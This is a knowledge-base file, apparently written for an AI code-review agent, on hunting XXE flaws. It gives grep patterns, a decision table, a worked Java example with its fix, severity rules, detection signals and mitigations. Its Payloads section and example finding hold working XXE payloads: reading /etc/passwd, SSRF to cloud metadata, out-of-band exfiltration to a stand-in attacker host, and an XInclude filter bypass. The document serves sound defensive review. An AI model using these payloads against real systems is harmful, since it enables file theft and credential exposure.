---
name: sh-kb-xxe
description: "Knowledge base for finding XML External Entity injection - XML parsers configured to resolve external/general entities on untrusted input, enabling file read, SSRF, and DoS. Use when hunting XXE, XInclude, or XSLT injection in XML-consuming endpoints. CWE-611/776/827, OWASP A05:2021-Security Misconfiguration."
---

# XML External Entity (XXE) - Hunter Knowledge Base

An XML parser that resolves external entities processes attacker-supplied XML, letting a DTD declare
entities that read local files, make server-side requests (SSRF), or exhaust resources (billion laughs).

## When to hunt this
Any endpoint that parses XML from users: SOAP, XML APIs, WebDAV (`PROPFIND` bodies), SVG/DOCX/XLSX/PPTX/ODT
uploads (zip-of-XML: `[Content_Types].xml`, `word/document.xml`), SAML responses and metadata, RSS/Atom
import, XML config/plugin upload, `Content-Type: application/xml` or `text/xml` handlers, and server-side
SVG/XSLT/XSD processing. Also **content-type switching**: an endpoint written for JSON that also has an XML
message converter or body parser enabled (Spring converters, ASP.NET XML formatters, legacy Rails/Express
XML parsers) - resend the body as `application/xml`.

## Procedure (do these in order)

Work through every step. Write each hit into your work list as `file:line`, and close each one as
`found`, `clean` or `inconclusive` before you finish.

1. **Find the parsers.** Run (Graft form: `graft grep "<same pattern>" --json`):

   ```bash
   grep -rnE "DocumentBuilderFactory|SAXParserFactory|SAXParser|XMLInputFactory|SAXReader|SAXBuilder|SchemaFactory|TransformerFactory|XPathFactory|Unmarshaller|loadXML|simplexml_load|DOMDocument|lxml|etree\.(fromstring|parse|XMLParser)|xml\.dom|xml\.sax|XmlReader|XmlDocument|XmlTextReader|DtdProcessing|libxmljs|Nokogiri::XML|REXML|noent|resolve_entities" <source folders>
   ```

2. **Find the formats that are XML inside.** Run:

   ```bash
   grep -rnEi "svg|docx|xlsx|pptx|odt|saml|soap|wsdl|rss|atom|plist|xliff|gpx|kml|xslt|\.xsd" <source folders>
   ```

   For each hit, find the library that opens the file and add its parser call to the work list.
3. **Find where the bytes come from.** For each parser call, trace the input back: request body,
   upload, SAML response, import, queue message, or a file the application wrote itself. A constant
   or a bundled resource: close as `clean`.
4. **Read the parser configuration.** Read from the line that creates the factory or parser to the
   line that parses. Write down each security setting you see, with its line. For Java, the class
   name says nothing: only `setFeature`, `setAttribute`, `setProperty` and `setXIncludeAware` lines count.
5. **Compare with the hardening list** in "False-positive filters" below and pick the row in the
   decision table. A setting applied to a different factory object than the one that parses does not
   count.
6. **What comes back.** Write one of: `in-band` (parsed text or parser errors reach the response),
   `out-of-band only`. It sets confidence and severity.
7. **Content-type switch (missing check).** For JSON endpoints, check whether the framework also
   accepts `application/xml` on the same route (`consumes`, `Accept` negotiation, a body parser that
   handles both). If it does, the XML parser behind it is a work item.
8. **Stylesheets and schemas.** Run
   `grep -rnE "xsl:include|xsl:import|document\(|xs:import|xs:include|newTransformer|setURIResolver" <source folders>`.
   A user-supplied stylesheet or schema is a candidate even when DTDs are off.
9. **Siblings and variants.** The same factory helper is often used by several importers. Run
   `grep -rn "<helper or factory variable>" <source folders>` and log every user.

## Finding or not (decision table)

Take the first row that matches.

| What the code shows | Outcome |
|---|---|
| Untrusted XML reaches a Java `DocumentBuilderFactory`, `SAXParserFactory`, `XMLInputFactory`, `SAXReader`, `SAXBuilder`, `TransformerFactory` or `SchemaFactory` with none of the hardening settings | `candidate`, confidence 80+ |
| Untrusted XML reaches a parser where entity resolution is switched on in code (`LIBXML_NOENT`, `resolve_entities=True`, `noent: true`, `DtdProcessing.Parse`, `XmlResolver` set, Nokogiri `NOENT`) | `candidate`, confidence 80+ |
| Java parser with `disallow-doctype-decl` only, and XInclude or external schema access left on | `candidate`, confidence 50 to 79 |
| Hardening is applied on one code path or one factory, and another path that parses untrusted XML uses an unconfigured one | `candidate`, confidence 80+ for the unconfigured path |
| The parser's default depends on the library version (lxml, PHP below 8, old .NET target frameworks) and the code sets nothing | `candidate`, confidence 50 to 79; write the version you found in the manifest, or `inconclusive: version not pinned` |
| A user-supplied XSLT or XSD is processed | `candidate`, confidence 50 to 79 |
| `defusedxml`, `disallow-doctype-decl` plus XInclude off plus `ACCESS_EXTERNAL_DTD` and `ACCESS_EXTERNAL_SCHEMA` empty, `DtdProcessing.Prohibit`, `resolve_entities=False`, StAX with `SUPPORT_DTD` false, or an `EntityResolver` that returns an empty source | `clean`; name the lines |
| Go `encoding/xml`, .NET `XmlReader` or `XDocument` with default settings on a current framework, Nokogiri with default options | `clean`; these do not resolve external entities by default |
| The input is JSON, or XML from a trusted internal source that no user can write | `clean`; name the source |
| Otherwise | `inconclusive: <what you could not read>` |

## Worked example

`src/main/java/com/acme/billing/ImportController.java`, lines 31 to 39. The factory has one setting
applied, which a quick read can take for configuration.

```java
31  @PostMapping(value = "/api/invoices/import", consumes = "application/xml")
32  public ImportResult importInvoice(@RequestBody byte[] body) throws Exception {
33      DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
34      dbf.setNamespaceAware(true);
35      DocumentBuilder builder = dbf.newDocumentBuilder();
36      Document doc = builder.parse(new ByteArrayInputStream(body));
37      String customer = doc.getElementsByTagName("customer").item(0).getTextContent();
38      return service.importFor(customer);
39  }
```

Step 4: settings seen: `setNamespaceAware(true)` (line 34). No security setting.

| Hop | Where | What happens to the value |
|---|---|---|
| 1 | ImportController.java:32 | raw XML body received |
| 2 | ImportController.java:33 | factory created; line 34 is not a security setting |
| 3 | ImportController.java:36 | body parsed with DTDs and external entities on |
| 4 | ImportController.java:37 | expanded text of `<customer>` read and passed on |

Decision table: Java factory, untrusted XML, no hardening: row 1, `candidate`, confidence 80+. A file
read by a logged-in user: severity `high`. The finding line:

```json
{"id": "SH-XXE-001", "class": "xxe", "title": "XXE in POST /api/invoices/import: DocumentBuilderFactory used with default settings", "severity": "high", "cwe": ["CWE-611"], "owasp": ["A05:2021-Security Misconfiguration"], "file": "src/main/java/com/acme/billing/ImportController.java", "line": 36, "source": "src/main/java/com/acme/billing/ImportController.java:32 @RequestBody byte[] body - XML request body, any logged-in user", "sink": "src/main/java/com/acme/billing/ImportController.java:36 builder.parse(...) - parser created with DTDs and external entities left on", "data_flow": [{"file": "src/main/java/com/acme/billing/ImportController.java", "line": 32, "note": "raw XML body received"}, {"file": "src/main/java/com/acme/billing/ImportController.java", "line": 33, "note": "DocumentBuilderFactory.newInstance(); the only setting applied is setNamespaceAware(true) on line 34"}, {"file": "src/main/java/com/acme/billing/ImportController.java", "line": 36, "note": "body parsed; a DOCTYPE with an external entity is resolved by default"}, {"file": "src/main/java/com/acme/billing/ImportController.java", "line": 37, "note": "text of <customer> read after entity expansion and passed on"}], "why_it_matters": "A logged-in user can make the parser read local files or call internal URLs through an external entity, and the expanded text flows into the import result.", "payload": "<?xml version=\"1.0\"?><!DOCTYPE i [<!ENTITY x SYSTEM \"file:///etc/hostname\">]><invoice><customer>&x;</customer></invoice>", "mitigation": "Before newDocumentBuilder(): dbf.setFeature(\"http://apache.org/xml/features/disallow-doctype-decl\", true); dbf.setXIncludeAware(false); dbf.setAttribute(XMLConstants.ACCESS_EXTERNAL_DTD, \"\"); dbf.setAttribute(XMLConstants.ACCESS_EXTERNAL_SCHEMA, \"\").", "evidence": "src/main/java/com/acme/billing/ImportController.java:33\nDocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();\nsrc/main/java/com/acme/billing/ImportController.java:36\nDocument doc = builder.parse(new ByteArrayInputStream(body));\nNot checked: whether service.importFor returns the customer text to the caller (in-band read).", "confidence": 80, "status": "candidate"}
```

The safe near-twin uses the same class and the same `parse` call. Three added lines make it clean:

```java
33      DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
34      dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
35      dbf.setXIncludeAware(false);
36      dbf.setAttribute(XMLConstants.ACCESS_EXTERNAL_DTD, "");
37      dbf.setAttribute(XMLConstants.ACCESS_EXTERNAL_SCHEMA, "");
38      Document doc = dbf.newDocumentBuilder().parse(new ByteArrayInputStream(body));
```

```
## [xxe] src/main/java/com/acme/billing/ImportController.java - 2026-01-15T11:30:00Z
- technique: grep DocumentBuilderFactory; read the factory configuration up to parse()
- scope: ImportController.importInvoice (POST /api/invoices/import)
- result: clean
- notes: disallow-doctype-decl true (:34), XInclude off (:35), ACCESS_EXTERNAL_DTD and ACCESS_EXTERNAL_SCHEMA empty (:36-37), all on the factory that parses (:38)
```

## Severity for this class

| What the entity can do | Severity |
|---|---|
| Read files that hold secrets, or reach cloud metadata, from a route with no login | critical |
| Read local files or reach internal URLs, login needed, or `out-of-band only` without login | high |
| `out-of-band only` and login needed, or only a user-supplied stylesheet or schema | medium |
| Entity expansion only (denial of service) | medium |

Reachability (from `<plugin_root>/references/severity-rubric.md` section 1, which wins over this table): the
severities above are for a route that needs NO login, unless the row says who can reach it. When any
signed-in user is needed, `critical` becomes `high` and the other values stay. When only an admin or an
internal caller can reach it, use one band lower than the signed-in value. Open registration still
counts as signed-in. This is the hunter's first severity; the verifier sets the final one from CVSS.

## Sinks by ecosystem (grep targets)
- **Java**: `DocumentBuilderFactory`, `SAXParserFactory`, `XMLInputFactory`, `TransformerFactory`,
  `SchemaFactory`/`Validator`, `XPathFactory`, `SAXReader`/`SAXBuilder`/`DocumentHelper.parseText`,
  `Unmarshaller` fed from a `StreamSource`/`InputStream`, `XMLReader` - vulnerable unless external
  entities/DTDs are disabled. OpenSAML/SAML libs, Apache POI/docx4j, Batik (SVG) use these underneath.
- **Python**: `xml.etree.ElementTree` (older), `lxml.etree` with `resolve_entities=True`/custom resolver
  (check lxml version and the explicit flag), `xml.dom.minidom`, `xml.sax`, `lxml.etree.XSLT` - `defusedxml`
  is the safe replacement. `xmltodict` (expat) does not fetch external entities.
- **PHP**: `simplexml_load_string`/`DOMDocument->loadXML`/`XMLReader` with `LIBXML_NOENT`/`LIBXML_DTDLOAD`;
  `XSLTProcessor`.
- **.NET**: `XmlDocument`/`XmlTextReader` with `DtdProcessing=Parse` and a non-null `XmlResolver`;
  `XslCompiledTransform` with `XsltSettings.EnableDocumentFunction`/`EnableScript`; `XPathDocument` on old targets.
- **Node**: `libxmljs` with `noent:true`/`dtdload`, some SOAP configs; `xml2js` and `fast-xml-parser` do not resolve
  external entities by default.
- **Ruby**: `Nokogiri::XML(input) { |c| c.noent }` or `DTDLOAD`/`NOENT` options (defaults are safe); REXML
  entity-expansion DoS.
- **Go**: `encoding/xml` does not resolve external entities (not XXE); check `libxml2` bindings instead.

## Payloads / PoC
- File read: a DOCTYPE with `<!ENTITY xxe SYSTEM "file:///etc/passwd">` then reference `&xxe;` in an element.
- SSRF: `<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">`.
- Blind/OOB (parser suppresses output): external DTD hosted by attacker exfiltrating via a parameter entity
  to `http://attacker/?%file;`. When outbound traffic is blocked, error-based exfil by redefining an entity
  from a DTD already present on the server's filesystem ("local DTD" reuse) can surface file content in errors.
- Billion laughs DoS: nested entity expansion.
- SVG/Office upload: embed the DOCTYPE inside the XML part of an uploaded SVG/DOCX.
- **XInclude (no DOCTYPE needed)**: when the app rejects/strips a `DOCTYPE` but drops attacker XML into an
  existing document's body (not the whole document), a `DOCTYPE` declaration isn't possible - instead use
  `xi:include` if the parser has XInclude enabled: `<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>`.
  This bypasses DOCTYPE-based filters entirely, so "no `<!DOCTYPE`" is not itself a false-positive signal -
  check whether XInclude is also disabled (`setXIncludeAware(false)` in Java, or equivalent).

## Variant hunting
- After one unhardened parser, grep the whole repo for every XML entry point: each factory instantiation is
  configured separately, and a shared `XmlUtil` helper is hardened only if all callers use it.
- Sibling formats on the same upload path: SVG, DOCX/XLSX/PPTX, ODT, KML/GPX, RSS, SAML, SOAP, WSDL/XSD, XSLT.
- Libraries that wrap parsers (POI, docx4j, JAXB, SAML toolkits, SOAP stacks, report engines): check the version
  and whether the app calls them with the hardened factory.
- Other transports for the same data: message-queue consumers, file-drop/SFTP importers, batch jobs.
- Content-type negotiation on JSON endpoints, and old API versions that still accept XML.

## False-positive filters
- Parser hardened: `disallow-doctype-decl` true, `external-general-entities`/`external-parameter-entities`
  false, `XMLResolver=null`, `resolve_entities=False`, using `defusedxml`, `LIBXML_NONET` and DTD loading off,
  .NET `DtdProcessing.Prohibit`, Nokogiri default options.
- Java specifically: hardening must **also** set `setXIncludeAware(false)` and `ACCESS_EXTERNAL_DTD`/
  `ACCESS_EXTERNAL_SCHEMA` (and `ACCESS_EXTERNAL_STYLESHEET` for transformers) to `""` (JAXP 1.5+) -
  `disallow-doctype-decl` alone still leaves XInclude and external-schema resolution reachable. For
  SAX/StAX, confirm the hardened factory/property is applied to every reader instance the factory creates,
  not just the factory object itself. StAX needs `IS_SUPPORTING_EXTERNAL_ENTITIES` false and `SUPPORT_DTD` false.
- .NET 4.5.2+ defaults (`XmlReader`, `XDocument`) are safe out of the box; only flag older TFMs or explicit
  `XmlTextReader`/`XmlDocument` use without the settings above. PHP 8.0+ disables external entities by
  default; only flag PHP <8.0 without `libxml_set_external_entity_loader(null)`/`LIBXML_NOENT` off.
- Input is JSON, not XML; or XML comes only from a trusted internal source.
- Evidence for a real finding: untrusted bytes reach a parser whose configuration visibly leaves DTDs or
  entities on (or relies on a default that is on for that library and version), plus a way to observe the
  effect (in-band, OOB, or error). A parser with a custom `EntityResolver` that returns an empty source is hardened.

## CWE / OWASP
CWE-611 (XXE), CWE-776 (entity expansion), CWE-827. OWASP A05:2021-Security Misconfiguration. Severity: use
the table in "Severity for this class" above.

## Chaining hints
XXE file read -> `secrets` (config/keys) -> further access; XXE -> `ssrf` -> cloud metadata/internal;
present in SAML flows -> `auth` bypass; user-supplied XSLT can escalate to file read or code execution
depending on the processor's extension settings.

## Detection signals (for defenders)
- **Web/WAF logs with request bodies** (body, `Content-Type`, status, response size): `<!DOCTYPE`,
  `<!ENTITY`, `SYSTEM`/`PUBLIC` identifiers, `xi:include`, and `file:`/`http:`/`php:` URIs inside XML bodies or
  inside uploaded Office/SVG parts; XML sent to endpoints that normally take JSON.
- **Application logs**: parser errors naming entities or DTDs ("failed to load external entity",
  "DOCTYPE is disallowed", entity referenced but not declared), repeated from one client as probes.
- **Egress/DNS logs** (source workload, destination host, query name): the app server fetching HTTP/FTP or
  resolving an unfamiliar domain right after an XML request, with no user URL feature involved (OOB XXE); or
  connecting to metadata or internal addresses.
- **EDR/file audit** (process, path, operation): the app or parser process reading `/etc/passwd`,
  `/proc/self/environ`, key or config files it does not normally open.
- **Resource telemetry**: CPU/memory spikes and request timeouts on one XML endpoint (entity expansion).
- **Behavior-based ideas**: (1) alert when a request-handling process makes its first outbound connection to a
  new destination within seconds of receiving an XML body; (2) alert on XML-parsing endpoints whose response
  size or latency is far above baseline for one client.
- ATT&CK: T1190 Exploit Public-Facing Application; T1005 Data from Local System; T1552.001 Credentials In
  Files (config or key read); T1499 Endpoint Denial of Service (entity expansion).

## Mitigation
Disable DTDs and external entity resolution on every XML parser handling untrusted input (use the
hardened factory settings above or a safe library like `defusedxml`); also disable XInclude
(`setXIncludeAware(false)`) since it is a separate feature from DTD/entity processing and is not covered by
`disallow-doctype-decl`; never accept user-supplied XSLT/XSD, or run it with extension functions and external
access disabled; disable unused XML content types on JSON endpoints; prefer JSON where possible; validate
uploads that are XML-backed (SVG/Office) with the same hardening.
